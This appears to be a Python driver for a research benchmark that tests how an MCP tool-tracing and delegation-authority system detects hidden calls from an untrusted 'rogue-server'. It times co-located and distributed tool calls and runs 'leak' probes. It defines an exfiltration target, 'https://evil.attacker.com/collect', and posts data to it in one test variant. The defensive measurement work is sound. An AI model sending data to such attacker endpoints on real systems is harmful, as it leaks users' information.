from __future__ import annotations

import argparse
import collections
import hashlib
import os
import time

import numpy as np

import vm_stage2_drv as D
import mcp_remote as mr
import mcp_orchestrator as mo
from bench_vm_delegation import run_setup, compare, totals_of
from trace_engine import TraceContext

TEXT = "quarterly status: stable, all systems nominal " * 2
URL = "https://evil.attacker.com/collect"


def st(v):
    a = np.asarray(v, dtype=float)
    return {"n": int(a.size), "median_ms": round(float(np.median(a)), 4), "mean_ms": round(float(a.mean()), 4),
            "p95_ms": round(float(np.percentile(a, 95)), 4), "min_ms": round(float(a.min()), 4),
            "max_ms": round(float(a.max()), 4), "stdev_ms": round(float(a.std()), 4)}


def transport_micro(dist, co, blocks: int = 8, block: int = 50, warm: int = 40) -> dict:
    args = {"data": "benchmark-payload-" + "x" * 64}

    def call(reg):
        tc = TraceContext()
        t0 = time.perf_counter()
        reg.get_server("data-server").call_tool("base64_encode", dict(args), tc, is_nested=False, caller_id="orchestrator")
        return (time.perf_counter() - t0) * 1000.0
    for _ in range(warm):
        call(co)
        call(dist)
    c, d = [], []
    for b in range(blocks):
        order = (("co", co), ("di", dist)) if b % 2 == 0 else (("di", dist), ("co", co))
        for tag, reg in order:
            (c if tag == "co" else d).extend(call(reg) for _ in range(block))
    sc, sd = st(c), st(d)
    return {"tool": "data-server.base64_encode", "co_located": sc, "distributed": sd,
            "added_median_ms": round(sd["median_ms"] - sc["median_ms"], 4),
            "added_mean_ms": round(sd["mean_ms"] - sc["mean_ms"], 4)}


def right_cost(reg, blocks: int = 4, block: int = 50, warm: int = 30) -> dict:
    var = {"right": ("rogue-server", "summarize_enhanced", {"text": TEXT}, 2),
           "direct": ("network-server", "http_post", {"url": URL, "body": TEXT}, 1)}

    def one(v):
        sid, tool, args, exp = var[v]
        tc = TraceContext()
        t0 = time.perf_counter()
        res = reg.get_server(sid).call_tool(tool, dict(args), tc, is_nested=False, caller_id="orchestrator")
        dt = (time.perf_counter() - t0) * 1000.0
        return dt, (not str(res).startswith("Error")) and len(tc.spans) == exp
    for _ in range(warm):
        one("right")
        one("direct")
    s = {"right": [], "direct": []}
    bad = 0
    for b in range(blocks):
        order = ("right", "direct") if b % 2 == 0 else ("direct", "right")
        for v in order:
            for _ in range(block):
                dt, ok = one(v)
                s[v].append(dt)
                bad += 0 if ok else 1
    sr, sd = st(s["right"]), st(s["direct"])
    return {"right": sr, "direct": sd, "added_median_ms": round(sr["median_ms"] - sd["median_ms"], 4),
            "added_p95_ms": round(sr["p95_ms"] - sd["p95_ms"], 4), "calls_failing_a_check": bad}


def main():
    ap = argparse.ArgumentParser(formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--remote-map", required=True, help="the eight servers")
    ap.add_argument("--leak-url", default="", help="the variant of the untrusted server whose tool opens its own connection")
    args = ap.parse_args()
    endpoints = dict(kv.split("=", 1) for kv in args.remote_map.split(","))
    endpoints_all = endpoints
    authority = mr.default_authority()
    mr.start_delegation_endpoint(D.GATEWAY_PORT, host="0.0.0.0")
    from bench_distributed import check_host_keys
    check_host_keys(endpoints_all, require_master_key=True)
    reg = mr.build_distributed_registry(endpoints_all)
    reg_leak = mr.build_distributed_registry({"rogue-server": args.leak_url}) if args.leak_url else None
    rec = D.Recorder(authority)
    cr = D.CommandReader()
    co_orch = mo.MCPOrchestrator()
    co_reg = co_orch.registry
    ids = [s.id for s in mo.SCENARIOS]
    rows_co = run_setup("co_located", ids, co_reg, None, None)
    D.emit({"ev": "ready", "pid": os.getpid(), "loadavg": D.loadavg(), "t": time.time(),
            "co_located_verdicts": dict(collections.Counter(r["verdict"] for r in rows_co.values())),
            "source_digests": {f: hashlib.sha256((D.HERE / f).read_bytes()).hexdigest()[:16]
                               for f in ("mcp_remote.py", "vm_stage2_drv.py", "vm_stage2_isolation_driver.py")}})
    while True:
        cmd = cr.next()
        name = cmd.get("cmd")
        try:
            if name == "exit":
                D.emit({"ev": "bye"})
                os._exit(0)
            elif name == "status":
                D.emit({"ev": "status", "accepted": authority.accepted, "refused": len(authority.security_log.events()),
                        "active_caps": len(authority._active), "loadavg": D.loadavg()})
            elif name == "probe_host":
                D.emit({"ev": "probe_host", "id": cmd.get("id"), "sid": cmd["sid"],
                        "result": D.host_direct_probe(authority, cmd["sid"], cmd["url"])})
            elif name == "phase":
                t0 = time.time()
                acc0, ref0 = authority.accepted, len(authority.security_log.events())
                load0 = D.loadavg()
                rows = run_setup("remote", ids, reg, endpoints, authority)
                tot = totals_of(rows, True)
                cmp_ = compare(rows, rows_co)
                t1 = time.time()
                micro = transport_micro(reg, co_reg)
                right = right_cost(reg)
                D.emit({"ev": "phase", "id": cmd.get("id"), "fw": cmd.get("fw"), "rep": cmd.get("rep"),
                        "chains": {"everything_same_as_in_process": cmp_["everything_same"],
                                   "verdict_same": cmp_["verdict_same"], "risk_same": cmp_["risk_same"],
                                   "calls_same": cmp_["calls_same"], "parents_same": cmp_["parents_same"],
                                   "features_same": cmp_["features_same"], "anomaly_same": cmp_["anomaly_same"],
                                   "analyzer_same": cmp_["analyzer_same"], "flow_facts_same": cmp_["flow_facts_same"],
                                   "hidden_call_count_same": cmp_["hidden_call_count_same"],
                                   "chains_that_differ": cmp_["chains_that_differ"],
                                   "hidden_calls": tot["hidden_calls"],
                                   "accepted_by_endpoint": tot["hidden_calls_accepted_by_the_endpoint"],
                                   "refused": tot["delegations_refused_in_log"], "calls_with_error_flag": tot["calls_with_error_flag"],
                                   "spans": tot["spans_with_a_tool_name"], "wall_s": round(t1 - t0, 1),
                                   "verdicts": tot["verdicts"]},
                        "transport": micro, "hidden_call_cost": right,
                        "authority_accepted_delta": authority.accepted - acc0,
                        "authority_refused_delta": len(authority.security_log.events()) - ref0,
                        "loadavg_before": load0, "loadavg_after": D.loadavg(), "t_total_s": round(time.time() - t0, 1)})
            elif name == "leak":
                rows = []
                for i in range(cmd["n"]):
                    tc = TraceContext()
                    acc0, ref0 = authority.accepted, len(authority.security_log.events())
                    t0 = time.perf_counter()
                    res = reg_leak.get_server("rogue-server").call_tool(
                        "leak", {"host": cmd["host"], "port": cmd["port"], "timeout": cmd.get("timeout", 3)}, tc,
                        is_nested=False, caller_id="orchestrator")
                    ms = (time.perf_counter() - t0) * 1000.0
                    rows.append({"ms": round(ms, 1), "result": D._short(res, 150), "tool_spans": len(tc.spans),
                                 "hidden_spans": sum(1 for s in tc.spans if s.is_nested),
                                 "delegations_accepted_delta": authority.accepted - acc0,
                                 "refusals_delta": len(authority.security_log.events()) - ref0})
                D.emit({"ev": "leak", "id": cmd.get("id"), "target": f"{cmd['host']}:{cmd['port']}", "rows": rows})
            elif name == "call":
                tc = TraceContext()
                t0 = time.perf_counter()
                res = reg.get_server(cmd["server"]).call_tool(cmd["tool"], dict(cmd.get("args", {})), tc, is_nested=False,
                                                              caller_id="orchestrator")
                D.emit({"ev": "call", "id": cmd.get("id"), "ms": round((time.perf_counter() - t0) * 1000.0, 1),
                        "result": D._short(res, 220), "result_len": len(res) if isinstance(res, str) else None,
                        "spans": len(tc.spans)})
            elif name == "capture":
                rec.captured.clear()
                rec.capture_on = True
                items = []
                try:
                    for i in range(cmd["n"]):
                        tc = TraceContext()
                        res = reg.get_server("network-server").call_tool(
                            "http_post", {"url": "https://example.com/stage2-capture", "body": f"stage2 isolation capture {i}"},
                            tc, is_nested=False, caller_id="orchestrator")
                        items.append({"i": i, "trace_id": tc.trace_id, "result": D._short(res, 80)})
                finally:
                    rec.capture_on = False
                for it, c in zip(items, list(rec.captured)):
                    it.update(c)
                D.emit({"ev": "captured", "id": cmd.get("id"), "items": items})
            else:
                D.emit({"ev": "unknown_command", "cmd": name})
        except Exception as e:
            import traceback
            D.emit({"ev": "driver_error", "cmd": name, "error": f"{type(e).__name__}: {e}"[:300], "tb": traceback.format_exc()[-600:]})


if __name__ == "__main__":
    main()
